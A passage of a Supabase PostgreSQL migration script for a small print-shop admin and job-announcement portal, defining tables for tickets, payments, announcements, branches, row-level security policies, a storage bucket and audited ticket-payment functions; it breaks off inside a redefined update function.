-- =====================================================================
-- Xerox Admin & Job Announcements Portal : Supabase PostgreSQL Schema
-- Mirrors all existing MySQL tables + adds Supabase Auth linkage,
-- strict RLS policies, Storage bucket policies, and atomic RPCs.
-- =====================================================================

-- ---------------------------------------------------------------------
-- Helper trigger: auto-update updated_at
-- ---------------------------------------------------------------------
create or replace function public.set_updated_at()
returns trigger
language plpgsql
set search_path = ''
as $$
begin
  new.updated_at := now();
  return new;
end;
$$;

-- ---------------------------------------------------------------------
-- 1. admins (single admin account linked to auth.users; no public signup)
-- ---------------------------------------------------------------------
create table if not exists public.admins (
  id              bigint generated always as identity primary key,
  auth_user_id    uuid unique references auth.users(id) on delete set null,
  username        varchar(100) not null unique,
  name            varchar(100) not null default 'Hari',
  password_hash   varchar(255) null,
  is_active       boolean not null default true,
  last_login_at   timestamptz null,
  last_login_ip   inet null,
  failed_attempts smallint not null default 0,
  locked_until    timestamptz null,
  created_at      timestamptz not null default now(),
  updated_at      timestamptz not null default now()
);

create index if not exists idx_admins_auth_user_id on public.admins (auth_user_id);

drop trigger if exists trg_admins_updated_at on public.admins;
create trigger trg_admins_updated_at
  before update on public.admins
  for each row execute function public.set_updated_at();

-- ---------------------------------------------------------------------
-- 2. refresh_tokens (schema parity / legacy session tracking)
-- ---------------------------------------------------------------------
create table if not exists public.refresh_tokens (
  id          bigint generated always as identity primary key,
  admin_id    bigint not null references public.admins(id) on delete cascade,
  family_id   char(32) not null,
  token_hash  char(64) not null unique,
  user_agent  varchar(255) null,
  ip          varchar(45) null,
  expires_at  timestamptz not null,
  revoked_at  timestamptz null,
  created_at  timestamptz not null default now()
);

create index if not exists idx_rt_admin on public.refresh_tokens (admin_id);
create index if not exists idx_rt_family on public.refresh_tokens (family_id);
create index if not exists idx_rt_expires on public.refresh_tokens (expires_at);

-- ---------------------------------------------------------------------
-- 3. login_attempts (audit / throttle log)
-- ---------------------------------------------------------------------
create table if not exists public.login_attempts (
  id          bigint generated always as identity primary key,
  username    varchar(100) not null,
  ip          varchar(45) not null,
  success     boolean not null default false,
  created_at  timestamptz not null default now()
);

create index if not exists idx_la_ip on public.login_attempts (ip, created_at);
create index if not exists idx_la_user on public.login_attempts (username, created_at);

-- ---------------------------------------------------------------------
-- 4. media (announcement images stored in Supabase Storage)
-- ---------------------------------------------------------------------
create table if not exists public.media (
  id            bigint generated always as identity primary key,
  disk_path     text not null,
  original_name text null,
  mime          varchar(100) not null,
  size_bytes    integer not null check (size_bytes >= 0),
  width         integer null,
  height        integer null,
  thumb_path    text null,
  large_path    text null,
  webp_path     text null,
  created_by    bigint not null references public.admins(id) on delete restrict,
  created_at    timestamptz not null default now()
);

create index if not exists idx_media_created_by on public.media (created_by);

-- ---------------------------------------------------------------------
-- 5. tickets
-- ---------------------------------------------------------------------
create table if not exists public.tickets (
  id              bigint generated always as identity primary key,
  ticket_code     varchar(20) unique,
  name            varchar(25) not null,
  mobile_no       char(10) not null,
  application_no  varchar(52) not null,
  total_amount    numeric(10,2) not null,
  advance_amount  numeric(10,2) not null default 0,
  balance_amount  numeric(10,2) not null default 0,
  address         varchar(250) null,
  ticket_date     date not null,
  status          varchar(10) not null default 'open',
  closed_at       timestamptz null,
  created_by      bigint not null references public.admins(id) on delete restrict,
  updated_by      bigint null references public.admins(id) on delete set null,
  created_at      timestamptz not null default now(),
  updated_at      timestamptz not null default now(),
  deleted_at      timestamptz null,
  constraint chk_tickets_total   check (total_amount >= 0 and total_amount <= 100000),
  constraint chk_tickets_advance check (advance_amount >= 0 and advance_amount <= 100000),
  constraint chk_tickets_balance check (balance_amount >= 0 and balance_amount <= 100000),
  constraint chk_tickets_adv_le_total check (advance_amount <= total_amount),
  constraint chk_tickets_balance_calc check (balance_amount = total_amount - advance_amount),
  constraint chk_tickets_status check ((status = 'paid' and balance_amount = 0) or (status = 'open' and balance_amount > 0))
);

create unique index if not exists uq_tickets_application_no
  on public.tickets (application_no)
  where deleted_at is null;

create index if not exists idx_tickets_date on public.tickets (ticket_date, deleted_at);
create index if not exists idx_tickets_mobile on public.tickets (mobile_no);
create index if not exists idx_tickets_name on public.tickets (name);
create index if not exists idx_tickets_created_by on public.tickets (created_by);
create index if not exists idx_tickets_updated_by on public.tickets (updated_by);
create index if not exists idx_tickets_balance on public.tickets (balance_amount);
create index if not exists idx_tickets_status on public.tickets (status, deleted_at, ticket_date);

create or replace function public.assign_ticket_code()
returns trigger
language plpgsql
set search_path = ''
as $$
begin
  if new.ticket_code is null then
    update public.tickets
    set ticket_code = 'TKT-' || lpad(new.id::text, 6, '0')
    where id = new.id;
  end if;
  return new;
end;
$$;

drop trigger if exists trg_tickets_code on public.tickets;
create trigger trg_tickets_code
  after insert on public.tickets
  for each row execute function public.assign_ticket_code();

drop trigger if exists trg_tickets_updated_at on public.tickets;
create trigger trg_tickets_updated_at
  before update on public.tickets
  for each row execute function public.set_updated_at();

-- ---------------------------------------------------------------------
-- 5b. ticket_payments (child of tickets)
-- ---------------------------------------------------------------------
create table if not exists public.ticket_payments (
  id          bigint generated always as identity primary key,
  ticket_id   bigint not null references public.tickets(id) on delete restrict,
  amount      numeric(10,2) not null check (amount > 0 and amount <= 100000),
  paid_on     date not null,
  method      varchar(10) not null default 'cash' check (method in ('cash', 'upi', 'other')),
  note        varchar(100) null,
  created_by  bigint not null references public.admins(id) on delete restrict,
  created_at  timestamptz not null default now()
);

create index if not exists idx_tp_ticket on public.ticket_payments (ticket_id, paid_on, id);
create index if not exists idx_tp_paid_on on public.ticket_payments (paid_on);
create index if not exists idx_tp_created_by on public.ticket_payments (created_by);

-- ---------------------------------------------------------------------
-- 6. announcements
-- ---------------------------------------------------------------------
create table if not exists public.announcements (
  id            bigint generated always as identity primary key,
  slug          varchar(120) not null unique,
  title         varchar(25) not null,
  description   varchar(500) null,
  media_id      bigint not null references public.media(id) on delete restrict,
  is_published  boolean not null default true,
  published_at  timestamptz not null default now(),
  created_by    bigint not null references public.admins(id) on delete restrict,
  updated_by    bigint null references public.admins(id) on delete set null,
  created_at    timestamptz not null default now(),
  updated_at    timestamptz not null default now(),
  deleted_at    timestamptz null
);

create index if not exists idx_ann_feed
  on public.announcements (published_at desc, id desc)
  where is_published = true and deleted_at is null;
create index if not exists idx_ann_media on public.announcements (media_id);
create index if not exists idx_ann_created_by on public.announcements (created_by);
create index if not exists idx_ann_updated_by on public.announcements (updated_by);

drop trigger if exists trg_announcements_updated_at on public.announcements;
create trigger trg_announcements_updated_at
  before update on public.announcements
  for each row execute function public.set_updated_at();

-- ---------------------------------------------------------------------
-- 7. audit_logs
-- ---------------------------------------------------------------------
create table if not exists public.audit_logs (
  id          bigint generated always as identity primary key,
  admin_id    bigint null references public.admins(id) on delete set null,
  action      varchar(30) not null,
  entity      varchar(50) not null,
  entity_id   bigint null,
  old_values  jsonb null,
  new_values  jsonb null,
  ip          text null,
  created_at  timestamptz not null default now()
);

create index if not exists idx_audit_entity on public.audit_logs (entity, entity_id);
create index if not exists idx_audit_admin on public.audit_logs (admin_id, created_at);

-- ---------------------------------------------------------------------
-- 8. settings
-- ---------------------------------------------------------------------
create table if not exists public.settings (
  setting_key   varchar(100) primary key,
  setting_value text null,
  updated_at    timestamptz not null default now()
);

drop trigger if exists trg_settings_updated_at on public.settings;
create trigger trg_settings_updated_at
  before update on public.settings
  for each row execute function public.set_updated_at();

-- ---------------------------------------------------------------------
-- 9. Seed settings (idempotent)
-- ---------------------------------------------------------------------
insert into public.settings (setting_key, setting_value) values
  ('whatsapp_number', '9876543210'),
  ('shop_name', 'Xerox & Online Service'),
  ('whatsapp_message_template', 'Vanakkam 🙏 I want to apply for: {title}. Link: {link}'),
  ('cache_version', '1')
on conflict (setting_key) do nothing;

-- ---------------------------------------------------------------------
-- 10. Explicit Privileges + Row Level Security (RLS)
-- ---------------------------------------------------------------------
grant usage on schema public to anon, authenticated;
grant usage, select on all sequences in schema public to authenticated;

-- Revoke broad defaults from anon, then grant strictly what is needed
revoke all on all tables in schema public from anon, authenticated;

grant select on public.announcements to anon;
grant select on public.media to anon;
grant select on public.settings to anon;

grant select, update on public.admins to authenticated;
grant select, insert, update, delete on public.refresh_tokens to authenticated;
grant select, insert on public.login_attempts to authenticated;
grant select, insert, update, delete on public.media to authenticated;
grant select, insert, update, delete on public.tickets to authenticated;
grant select, insert, update, delete on public.ticket_payments to authenticated;
grant select, insert, update, delete on public.announcements to authenticated;
grant select, insert on public.audit_logs to authenticated;
grant select, insert, update on public.settings to authenticated;

alter table public.admins enable row level security;
alter table public.refresh_tokens enable row level security;
alter table public.login_attempts enable row level security;
alter table public.media enable row level security;
alter table public.tickets enable row level security;
alter table public.ticket_payments enable row level security;
alter table public.announcements enable row level security;
alter table public.audit_logs enable row level security;
alter table public.settings enable row level security;

-- admins: an authenticated admin can view & update only their own active row
drop policy if exists "admins_self_select" on public.admins;
create policy "admins_self_select" on public.admins
  for select to authenticated
  using (auth_user_id = (select auth.uid()) and is_active = true);

drop policy if exists "admins_self_update" on public.admins;
create policy "admins_self_update" on public.admins
  for update to authenticated
  using (auth_user_id = (select auth.uid()) and is_active = true)
  with check (auth_user_id = (select auth.uid()) and is_active = true);

-- refresh_tokens: active admin only
drop policy if exists "rt_admin_all" on public.refresh_tokens;
create policy "rt_admin_all" on public.refresh_tokens
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true and a.id = refresh_tokens.admin_id))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true and a.id = refresh_tokens.admin_id));

-- login_attempts: active admin only
drop policy if exists "la_admin_select" on public.login_attempts;
create policy "la_admin_select" on public.login_attempts
  for select to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

drop policy if exists "la_admin_insert" on public.login_attempts;
create policy "la_admin_insert" on public.login_attempts
  for insert to authenticated
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- tickets: active admin only (no anon access)
drop policy if exists "tickets_admin_all" on public.tickets;
create policy "tickets_admin_all" on public.tickets
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- ticket_payments: active admin only
drop policy if exists "tp_admin_all" on public.ticket_payments;
create policy "tp_admin_all" on public.ticket_payments
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- announcements: anon can read published non-deleted rows; active admin can manage all
drop policy if exists "ann_public_select" on public.announcements;
create policy "ann_public_select" on public.announcements
  for select to anon
  using (is_published = true and deleted_at is null);

drop policy if exists "ann_admin_all" on public.announcements;
create policy "ann_admin_all" on public.announcements
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- media: anon can read media linked to published non-deleted announcements; active admin can manage all
drop policy if exists "media_public_select" on public.media;
create policy "media_public_select" on public.media
  for select to anon
  using (exists (
    select 1 from public.announcements ann
    where ann.media_id = media.id and ann.is_published = true and ann.deleted_at is null
  ));

drop policy if exists "media_admin_all" on public.media;
create policy "media_admin_all" on public.media
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- audit_logs: active admin only
drop policy if exists "audit_admin_select" on public.audit_logs;
create policy "audit_admin_select" on public.audit_logs
  for select to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

drop policy if exists "audit_admin_insert" on public.audit_logs;
create policy "audit_admin_insert" on public.audit_logs
  for insert to authenticated
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- settings: anon can only read public config keys; active admin can manage all
drop policy if exists "settings_public_select" on public.settings;
create policy "settings_public_select" on public.settings
  for select to anon
  using (setting_key in ('whatsapp_number', 'shop_name', 'whatsapp_message_template'));

drop policy if exists "settings_admin_all" on public.settings;
create policy "settings_admin_all" on public.settings
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- ---------------------------------------------------------------------
-- 11. Atomic RPCs (SECURITY INVOKER — RLS enforced for authenticated admin)
-- ---------------------------------------------------------------------
create or replace function public.current_admin_id()
returns bigint
language sql
stable
security invoker
set search_path = ''
as $$
  select id from public.admins
  where auth_user_id = (select auth.uid()) and is_active = true
  limit 1;
$$;

create or replace function public.create_ticket_with_payment(
  p_name text,
  p_mobile_no text,
  p_application_no text,
  p_total_amount numeric,
  p_advance_amount numeric,
  p_address text,
  p_ticket_date date
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_adv numeric(10,2) := round(coalesce(p_advance_amount, 0)::numeric, 2);
  v_tot numeric(10,2) := round(p_total_amount::numeric, 2);
  v_bal numeric(10,2) := round((v_tot - v_adv)::numeric, 2);
  v_paid boolean := v_bal <= 0;
  v_row public.tickets;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  insert into public.tickets (
    name, mobile_no, application_no, total_amount, advance_amount, balance_amount,
    address, ticket_date, status, closed_at, created_by
  ) values (
    trim(p_name),
    trim(p_mobile_no),
    trim(p_application_no),
    v_tot,
    v_adv,
    greatest(0, v_bal),
    nullif(trim(coalesce(p_address, '')), ''),
    p_ticket_date,
    case when v_paid then 'paid' else 'open' end,
    case when v_paid then now() else null end,
    v_admin_id
  )
  returning * into v_row;

  -- Re-fetch so ticket_code set by AFTER INSERT trigger is populated
  select * into v_row from public.tickets where id = v_row.id;

  if v_adv > 0 then
    insert into public.ticket_payments (ticket_id, amount, paid_on, method, note, created_by)
    values (v_row.id, v_adv, p_ticket_date, 'cash', case when v_paid then 'Paid in full' else 'Advance' end, v_admin_id);
  end if;

  insert into public.audit_logs (admin_id, action, entity, entity_id, new_values)
  values (v_admin_id, 'create', 'ticket', v_row.id, to_jsonb(v_row));

  return v_row;
end;
$$;

create or replace function public.update_ticket_safe(
  p_id bigint,
  p_name text,
  p_mobile_no text,
  p_application_no text,
  p_total_amount numeric,
  p_address text,
  p_ticket_date date
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_old public.tickets;
  v_new public.tickets;
  v_tot numeric(10,2) := round(p_total_amount::numeric, 2);
  v_paid_so_far numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_old
  from public.tickets
  where id = p_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_old.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_so_far
  from public.ticket_payments
  where ticket_id = p_id;

  if v_tot < v_paid_so_far then
    raise exception 'MIN_TOTAL: Total cannot be less than the amount already paid (Rs. %)', to_char(v_paid_so_far, 'FM999999990.00') using errcode = 'P0001';
  end if;

  v_bal := round((v_tot - v_paid_so_far)::numeric, 2);
  v_paid_now := v_bal <= 0;

  update public.tickets set
    name = trim(p_name),
    mobile_no = trim(p_mobile_no),
    application_no = trim(p_application_no),
    total_amount = v_tot,
    advance_amount = v_paid_so_far,
    balance_amount = greatest(0, v_bal),
    address = nullif(trim(coalesce(p_address, '')), ''),
    ticket_date = p_ticket_date,
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_old.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_id
  returning * into v_new;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values, new_values)
  values (v_admin_id, 'update', 'ticket', p_id, to_jsonb(v_old), to_jsonb(v_new));

  return v_new;
end;
$$;

create or replace function public.add_ticket_payment(
  p_ticket_id bigint,
  p_amount numeric,
  p_paid_on date,
  p_method text,
  p_note text
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_t public.tickets;
  v_amt numeric(10,2) := round(p_amount::numeric, 2);
  v_paid_sum numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
  v_pid bigint;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_t
  from public.tickets
  where id = p_ticket_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_t.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  if v_amt <= 0 or v_amt > v_t.balance_amount then
    raise exception 'AMOUNT_EXCEEDS: Amount cannot exceed balance (Rs. %)', to_char(v_t.balance_amount, 'FM999999990.00') using errcode = 'P0001';
  end if;

  insert into public.ticket_payments (ticket_id, amount, paid_on, method, note, created_by)
  values (p_ticket_id, v_amt, p_paid_on, p_method, nullif(trim(coalesce(p_note, '')), ''), v_admin_id)
  returning id into v_pid;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_sum
  from public.ticket_payments
  where ticket_id = p_ticket_id;

  v_bal := round((v_t.total_amount - v_paid_sum)::numeric, 2);
  v_paid_now := v_bal <= 0;

  update public.tickets set
    advance_amount = v_paid_sum,
    balance_amount = greatest(0, v_bal),
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_t.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_ticket_id
  returning * into v_t;

  insert into public.audit_logs (admin_id, action, entity, entity_id, new_values)
  values (v_admin_id, 'create', 'ticket_payment', v_pid, jsonb_build_object('ticket_id', p_ticket_id, 'amount', v_amt, 'paid_on', p_paid_on, 'method', p_method));

  return v_t;
end;
$$;

create or replace function public.remove_ticket_payment(
  p_ticket_id bigint,
  p_payment_id bigint
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_t public.tickets;
  v_p public.ticket_payments;
  v_paid_sum numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_t
  from public.tickets
  where id = p_ticket_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_t.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  delete from public.ticket_payments
  where id = p_payment_id and ticket_id = p_ticket_id
  returning * into v_p;

  if not found then
    raise exception 'Payment not found' using errcode = 'P0002';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_sum
  from public.ticket_payments
  where ticket_id = p_ticket_id;

  v_bal := round((v_t.total_amount - v_paid_sum)::numeric, 2);
  v_paid_now := v_bal <= 0;

  update public.tickets set
    advance_amount = v_paid_sum,
    balance_amount = greatest(0, v_bal),
    status = case when v_paid_now then 'paid' else 'open' end,
    closed_at = case when v_paid_now then coalesce(v_t.closed_at, now()) else null end,
    updated_by = v_admin_id
  where id = p_ticket_id
  returning * into v_t;

  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values)
  values (v_admin_id, 'delete', 'ticket_payment', p_payment_id, to_jsonb(v_p));

  return v_t;
end;
$$;

create or replace function public.soft_delete_ticket(p_id bigint)
returns void
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_old public.tickets;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_old from public.tickets where id = p_id and deleted_at is null for update;
  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;
  if v_old.status = 'paid' then
    raise exception 'LOCKED: Paid tickets cannot be deleted.' using errcode = 'P0001';
  end if;

  update public.tickets set deleted_at = now(), updated_by = v_admin_id where id = p_id;
  insert into public.audit_logs (admin_id, action, entity, entity_id, old_values)
  values (v_admin_id, 'delete', 'ticket', p_id, to_jsonb(v_old));
end;
$$;

create or replace function public.get_tickets_report_totals(
  p_search text default null,
  p_date_from date default null,
  p_date_to date default null
)
returns table (
  total numeric,
  advance numeric,
  balance numeric,
  record_count bigint
)
language sql
stable
security invoker
set search_path = ''
as $$
  select
    coalesce(sum(total_amount), 0)::numeric as total,
    coalesce(sum(advance_amount), 0)::numeric as advance,
    coalesce(sum(balance_amount), 0)::numeric as balance,
    count(*)::bigint as record_count
  from public.tickets
  where deleted_at is null
    and (p_date_from is null or ticket_date >= p_date_from)
    and (p_date_to is null or ticket_date <= p_date_to)
    and (
      nullif(trim(coalesce(p_search, '')), '') is null
      or name ilike '%' || trim(p_search) || '%'
      or mobile_no ilike '%' || trim(p_search) || '%'
      or application_no ilike '%' || trim(p_search) || '%'
      or ticket_code ilike '%' || trim(p_search) || '%'
    );
$$;

create or replace function public.record_admin_login(p_ip text default null)
returns public.admins
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin public.admins;
begin
  update public.admins
  set last_login_at = now(),
      last_login_ip = case when p_ip is not null and p_ip <> '' then p_ip::inet else last_login_ip end,
      failed_attempts = 0,
      locked_until = null
  where auth_user_id = (select auth.uid()) and is_active = true
  returning * into v_admin;

  if found then
    insert into public.login_attempts (username, ip, success)
    values (v_admin.username, coalesce(nullif(p_ip, ''), 'unknown'), true);

    insert into public.audit_logs (admin_id, action, entity, entity_id, ip)
    values (v_admin.id, 'login', 'admin', v_admin.id, p_ip);
  end if;

  return v_admin;
end;
$$;

grant execute on function public.current_admin_id() to authenticated;
grant execute on function public.create_ticket_with_payment(text, text, text, numeric, numeric, text, date) to authenticated;
grant execute on function public.update_ticket_safe(bigint, text, text, text, numeric, text, date) to authenticated;
grant execute on function public.add_ticket_payment(bigint, numeric, date, text, text) to authenticated;
grant execute on function public.remove_ticket_payment(bigint, bigint) to authenticated;
grant execute on function public.soft_delete_ticket(bigint) to authenticated;
grant execute on function public.get_tickets_report_totals(text, date, date) to authenticated;
grant execute on function public.record_admin_login(text) to authenticated;

-- ---------------------------------------------------------------------
-- 12. Storage bucket + RLS policies for announcement images
-- ---------------------------------------------------------------------
insert into storage.buckets (id, name, public, file_size_limit, allowed_mime_types)
values ('announcements', 'announcements', true, 2097152, array['image/jpeg', 'image/png', 'image/gif', 'image/webp'])
on conflict (id) do update
set public = excluded.public,
    file_size_limit = excluded.file_size_limit,
    allowed_mime_types = excluded.allowed_mime_types;

drop policy if exists "announcements_public_read" on storage.objects;
create policy "announcements_public_read" on storage.objects
  for select to public
  using (bucket_id = 'announcements');

drop policy if exists "announcements_admin_select" on storage.objects;
create policy "announcements_admin_select" on storage.objects
  for select to authenticated
  using (
    bucket_id = 'announcements'
    and exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true)
  );

drop policy if exists "announcements_admin_insert" on storage.objects;
create policy "announcements_admin_insert" on storage.objects
  for insert to authenticated
  with check (
    bucket_id = 'announcements'
    and exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true)
  );

drop policy if exists "announcements_admin_update" on storage.objects;
create policy "announcements_admin_update" on storage.objects
  for update to authenticated
  using (
    bucket_id = 'announcements'
    and exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true)
  )
  with check (
    bucket_id = 'announcements'
    and exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true)
  );

drop policy if exists "announcements_admin_delete" on storage.objects;
create policy "announcements_admin_delete" on storage.objects
  for delete to authenticated
  using (
    bucket_id = 'announcements'
    and exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true)
  );
-- =====================================================================
-- Migration 002: Master Branches + Ticket Branch, Drive Link & Optional Total
-- =====================================================================

-- ---------------------------------------------------------------------
-- 1. branches (Master table for ticket branch dropdown)
-- ---------------------------------------------------------------------
create table if not exists public.branches (
  id            bigint generated always as identity primary key,
  name          varchar(100) not null,
  is_published  boolean not null default true,
  created_by    bigint not null references public.admins(id) on delete restrict,
  updated_by    bigint null references public.admins(id) on delete set null,
  created_at    timestamptz not null default now(),
  updated_at    timestamptz not null default now(),
  deleted_at    timestamptz null
);

create unique index if not exists uq_branches_name
  on public.branches (lower(name))
  where deleted_at is null;

create index if not exists idx_branches_active
  on public.branches (is_published, deleted_at, name);

create index if not exists idx_branches_created_by on public.branches (created_by);
create index if not exists idx_branches_updated_by on public.branches (updated_by);

drop trigger if exists trg_branches_updated_at on public.branches;
create trigger trg_branches_updated_at
  before update on public.branches
  for each row execute function public.set_updated_at();

grant select, insert, update, delete on public.branches to authenticated;
grant usage, select on all sequences in schema public to authenticated;

alter table public.branches enable row level security;

drop policy if exists "branches_admin_all" on public.branches;
create policy "branches_admin_all" on public.branches
  for all to authenticated
  using (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true))
  with check (exists (select 1 from public.admins a where a.auth_user_id = (select auth.uid()) and a.is_active = true));

-- ---------------------------------------------------------------------
-- 2. tickets: add branch_id, drive_link, and allow total_amount = 0 as open
-- ---------------------------------------------------------------------
alter table public.tickets
  add column if not exists branch_id bigint null references public.branches(id) on delete set null,
  add column if not exists drive_link varchar(500) null;

create index if not exists idx_tickets_branch_id on public.tickets (branch_id);

alter table public.tickets
  alter column total_amount set default 0;

alter table public.tickets drop constraint if exists chk_tickets_status;
alter table public.tickets add constraint chk_tickets_status
  check (
    status in ('open', 'paid')
    and (
      (status = 'paid' and total_amount > 0 and balance_amount = 0)
      or (status = 'open' and (total_amount = 0 or balance_amount > 0))
    )
  );

-- ---------------------------------------------------------------------
-- 3. Update ticket RPCs for branch_id, drive_link, optional total_amount
-- ---------------------------------------------------------------------
drop function if exists public.create_ticket_with_payment(text, text, text, numeric, numeric, text, date);
create or replace function public.create_ticket_with_payment(
  p_name text,
  p_mobile_no text,
  p_application_no text,
  p_total_amount numeric default 0,
  p_advance_amount numeric default 0,
  p_address text default null,
  p_ticket_date date default current_date,
  p_branch_id bigint default null,
  p_drive_link text default null
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_tot numeric(10,2) := round(coalesce(p_total_amount, 0)::numeric, 2);
  v_adv numeric(10,2) := round(coalesce(p_advance_amount, 0)::numeric, 2);
  v_bal numeric(10,2) := round((v_tot - v_adv)::numeric, 2);
  v_paid boolean := (v_tot > 0) and (v_bal <= 0);
  v_drive text := nullif(trim(coalesce(p_drive_link, '')), '');
  v_row public.tickets;
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  if p_branch_id is not null and not exists (
    select 1 from public.branches where id = p_branch_id and deleted_at is null
  ) then
    raise exception 'INVALID_BRANCH: Selected branch was not found.' using errcode = 'P0001';
  end if;

  insert into public.tickets (
    name, mobile_no, application_no, total_amount, advance_amount, balance_amount,
    address, ticket_date, branch_id, drive_link, status, closed_at, created_by
  ) values (
    trim(p_name),
    trim(p_mobile_no),
    trim(p_application_no),
    v_tot,
    v_adv,
    greatest(0, v_bal),
    nullif(trim(coalesce(p_address, '')), ''),
    p_ticket_date,
    p_branch_id,
    v_drive,
    case when v_paid then 'paid' else 'open' end,
    case when v_paid then now() else null end,
    v_admin_id
  )
  returning * into v_row;

  select * into v_row from public.tickets where id = v_row.id;

  if v_adv > 0 then
    insert into public.ticket_payments (ticket_id, amount, paid_on, method, note, created_by)
    values (v_row.id, v_adv, p_ticket_date, 'cash', case when v_paid then 'Paid in full' else 'Advance' end, v_admin_id);
  end if;

  insert into public.audit_logs (admin_id, action, entity, entity_id, new_values)
  values (v_admin_id, 'create', 'ticket', v_row.id, to_jsonb(v_row));

  return v_row;
end;
$$;

drop function if exists public.update_ticket_safe(bigint, text, text, text, numeric, text, date);
create or replace function public.update_ticket_safe(
  p_id bigint,
  p_name text,
  p_mobile_no text,
  p_application_no text,
  p_total_amount numeric default 0,
  p_address text default null,
  p_ticket_date date default current_date,
  p_branch_id bigint default null,
  p_drive_link text default null
)
returns public.tickets
language plpgsql
security invoker
set search_path = ''
as $$
declare
  v_admin_id bigint := public.current_admin_id();
  v_old public.tickets;
  v_new public.tickets;
  v_tot numeric(10,2) := round(coalesce(p_total_amount, 0)::numeric, 2);
  v_paid_so_far numeric(10,2);
  v_bal numeric(10,2);
  v_paid_now boolean;
  v_drive text := nullif(trim(coalesce(p_drive_link, '')), '');
begin
  if v_admin_id is null then
    raise exception 'Unauthenticated' using errcode = '42501';
  end if;

  select * into v_old
  from public.tickets
  where id = p_id and deleted_at is null
  for update;

  if not found then
    raise exception 'Ticket not found' using errcode = 'P0002';
  end if;

  if v_old.status = 'paid' then
    raise exception 'LOCKED: This ticket is fully paid and locked.' using errcode = 'P0001';
  end if;

  if p_branch_id is not null and not exists (
    select 1 from public.branches where id = p_branch_id and deleted_at is null
  ) then
    raise exception 'INVALID_BRANCH: Selected branch was not found.' using errcode = 'P0001';
  end if;

  select coalesce(sum(amount), 0)::numeric(10,2) into v_paid_so_far
  from public.ticket_payments
  where ticket_id = p_id;

  if v_tot < v_paid_so_far then
